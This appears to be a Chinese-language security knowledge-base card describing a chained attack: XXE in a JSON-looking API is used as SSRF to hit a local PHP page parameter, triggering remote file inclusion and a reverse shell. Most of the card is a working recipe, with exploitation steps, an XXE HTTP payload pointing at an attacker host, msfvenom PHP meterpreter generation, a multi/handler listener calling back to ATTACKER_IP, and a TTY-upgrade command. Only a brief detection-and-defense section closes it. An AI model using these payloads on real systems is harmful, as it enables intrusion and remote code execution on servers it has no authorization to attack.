---
id: web-generic-xxe-entity-ssrf-trigger-internal-rfi-rce
title: JSON API 端点实际解析 XML 的 XXE 当 SSRF：外部实体 SYSTEM 指向 http://127.0.0.1:4/index.php?page=http://attacker/shell，借服务器本机请求触发 page 参数的远程文件包含拿到 shell
type: scenario
domain: web
path: web/generic/xxe
technique: xxe-entity-ssrf-trigger-local-rfi-rce
tags:
- php
- xxe
- ssrf
- rfi
- file-inclusion
- nginx
- json-api
- reverse-shell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1427
  verified_at: '2026-12-20T14:42:11+08:00'
  notes: 已对照原文与图01-19核对：56423 端口返回 {"Heartbeat":{"Ping":"Pong"}}（图07）却解析 XML；图10 直接 SYSTEM 指 http://<attacker>/shell.php 无回连；图11 改为 SYSTEM http://127.0.0.1:4/index.php?page=http://<attacker>/shell（Content-Length 158）后图12 收到 meterpreter/php/linux 并经 python pty.spawn 升级；图02/03 证实 4 端口 index.php?page=home 维护页；图08/09 为 msfvenom php/meterpreter 与 handler，均与卡片一致。dedup_review 核对成立：既有 xxe-php-filter-ssrf-internal-lfi-chain 卡（cos 0.882）目标是 php://filter 读源码/LFI，本卡是 page 参数 RFI 执行 PHP 拿 shell，sink 不同，互链保留。卡片无靶场平台名/靶机名/域名/IP（已 grep），domain=web 与 path=web/generic/xxe 一致；原文无组件版本，未设 affected_versions；非 DoS。
url: /docs/web/generic/xxe/web-generic-xxe-entity-ssrf-trigger-internal-rfi-rce/
draft: false
kb_aliases:
- XXE 触发本地 RFI
- XXE SSRF 打内网 RFI
- JSON API 的 XXE
- Heartbeat Ping Pong XXE
- XXE + RFI 组合 getshell
- SYSTEM 实体指向本机 page 参数
---

## 一句话结论

某端口返回 JSON（`{"Heartbeat":{"Ping":"Pong"}}`）的 API，实际仍会解析请求体里的 XML 且允许外部实体；同机 4 端口的 PHP 站点 `index.php?page=` 疑似远程文件包含。直接把外部实体 `SYSTEM` 设为攻击者的 `http://attacker/shell.php` 只会被解析器「读内容」而不执行（拿不到回连）；于是把实体 URL 改成 `http://127.0.0.1:4/index.php?page=http://attacker/shell`——解析器为取实体内容向本机 4 端口发起 HTTP 请求，这个请求带着 `page` 远程 URL 触发 RFI，PHP include 攻击者脚本 → 反向 shell。

## 原理

- **JSON 外观不等于只吃 JSON**：该 API 无参数访问返回 JSON 心跳（`Heartbeat/Ping/Pong`），但服务端真实路径仍用 XML 解析器处理请求体（把 XML 丢给该端点会被解析）。Content-Type 不设或设为 XML 时即可投递 `<!DOCTYPE ... ENTITY>`。
- **XXE 的外部实体是一次 HTTP 请求（SSRF）**：libxml 等解析器遇到 `<!ENTITY xxe SYSTEM "http://host/url">` 会向该 URL 发 GET 并把响应作为实体内容（或报错回显）。这使 XXE 天然具备 SSRF 面：可以让服务器自己访问「只有服务器自己方便访问」的地址。
- **为什么直接打 shell.php 不行**：单独把实体指向 `http://attacker/shell.php` 时，服务器只是把 shell.php 的源码文本拉回来当实体值——PHP 代码没有被执行，因此不会有反弹连接（原文第一步即如此，失败）。
- **组合 RFI**：同站 4 端口的 `index.php?page=` 参数走 PHP include；若 `allow_url_include=On`，include 远程 URL 会把远程 PHP 当本地文件执行（RFI）。把 XXE 实体 URL 指向 `http://127.0.0.1:4/index.php?page=http://attacker/shell` 后：解析器为了取实体而访问本机 4 端口 → 站点 include 攻击者远程脚本 → 执行 → 反连攻击者监听的 handler。
- **为什么套一层本机 URL 反而成**：攻击的核心不是「连到」自己的脚本，而是让**服务器上的 PHP 解释器**去 include 它。XXE 只是把「HTTP 请求」这个动作交给服务器自己完成，从而把 XXE（读文件/发请求）与 RFI（执行 PHP）两处小问题拼成 RCE。
- **反弹载荷**：`msfvenom -p php/meterpreter/reverse_tcp lhost=<ip> lport=<port> -f raw > shell.php` 由攻击机 `python -m SimpleHTTPServer 80` 托管，msf `multi/handler` 接回 meterpreter（PHP/linux），再 `python -c "import pty; pty.spawn('/bin/bash')"` 升级 TTY。

## 触发条件

- 存在一个接受 XML 且外部实体未被禁用的服务端点（不一定长得像 XML 服务，JSON 外观的 API 也要测）。
- 同机/内网另有一个可被服务器自身访问的 RFI 入口（`page` 等参数可控且 `allow_url_include=On`）。
- 攻击者能托管恶意 PHP 并可被目标出站访问。
- 解析器会为外部实体发起 HTTP 请求（默认即会；部分解析器默认不解析外部通用实体，需确认）。

## 利用步骤

1. 侦察：未授权口令即可访问的 JSON 心跳端点（本例 56423 端口 `{"Heartbeat":{"Ping":"Pong"}}`）大概率走 XML 解析；用 Burp 重放把 body 换成带 `<!DOCTYPE ... ENTITY>` 的 XML 测试。
2. 先验证实体生效：实体指向攻击机 HTTP 服务，观察访问日志（本例日志显示命中 shell.php 但无回连，说明只是被当文本取回）。
3. 找到同机 include 型参数：4 端口维护页的「try again」链接带出 `index.php?page=home` → 试 `page=http://attacker/` 判断 RFI。
4. 攻击机准备：生成 PHP/其他反弹载荷放到 HTTP 服务根下；msf `multi/handler` 监听。
5. 把 XXE 载荷的实体 URL 改为 `http://127.0.0.1:4/index.php?page=http://attacker/shell`，POST 到 56423 端点触发 → RFI 执行 → 收到 meterpreter。
6. 升级 TTY：meterpreter `shell` → `python -c "import pty; pty.spawn('/bin/bash')"`。

## PoC

```http
POST / HTTP/1.1
Host: TARGET:56423
Content-Length: 158

<?xml version="1.0" encoding="UTF-8" ?>
<!DOCTYPE hack [<!ENTITY xxe SYSTEM "http://127.0.0.1:4/index.php?page=http://ATTACKER/shell" >]>
<foo>&xxe;</foo>
```

```bash
# 攻击机准备
msfvenom -p php/meterpreter/reverse_tcp lhost=ATTACKER_IP lport=4444 -f raw > shell.php
python -m SimpleHTTPServer 80
msfconsole -q -x "use exploit/multi/handler; set payload php/meterpreter/reverse_tcp; set lhost ATTACKER_IP; set lport 4444; run"
# 收到 meterpreter 后
sql shell
python -c "import pty; pty.spawn('/bin/bash')"
```

## 变体与关联

- 关联：[[web-generic-xxe-php-filter-ssrf-internal-lfi-chain]]（同样把 XXE 当 SSRF 打内网 include/文件读取入口，但该卡走 php://filter 读源码与 flag；本卡是把内网 RFI 当执行点拿 shell，目标、载荷与后续链不同）。
- 关联：[[web-php-file-inclusion-rfi-http-include-rce]]（RFI 本身的基础卡）。
- 变体：XXE-SSRF 的内网目标也可以是仅监听 127.0.0.1 的管理接口、phpMyAdmin、缓存中毒等；实体协议还可用 `php://filter`、`expect://`、`gopher://`（取决于解析器支持的协议）。
- 变体：盲 XXE 时可经 OOB（外部 DTD / FTP / HTTP 日志）判断实体是否被解析。
- 边界：需 PHP `allow_url_include=On`；实体 URL 中的查询串需 URL 合法（含空格等特殊字符时用编码）；若解析器禁用外部通用实体或网络访问，则改走文件读取型 XXE。

## 检测与防御

- 检测：POST body 中出现 `<!DOCTYPE`/`<!ENTITY`/`SYSTEM`；异常地由服务器自身 IP 发起的内网请求（127.0.0.1:4 带 http URL 的 page 参数）；出站到非业务域名的 HTTP 请求。
- 防御：XML 解析禁用外部实体（PHP `libxml_disable_entity_loader(true)` / PHP 8 默认、Java `disallow-doctype-decl`）；`allow_url_include=Off` 且 include 参数白名单；维护模式页面不要暴露可被远程包含的参数。
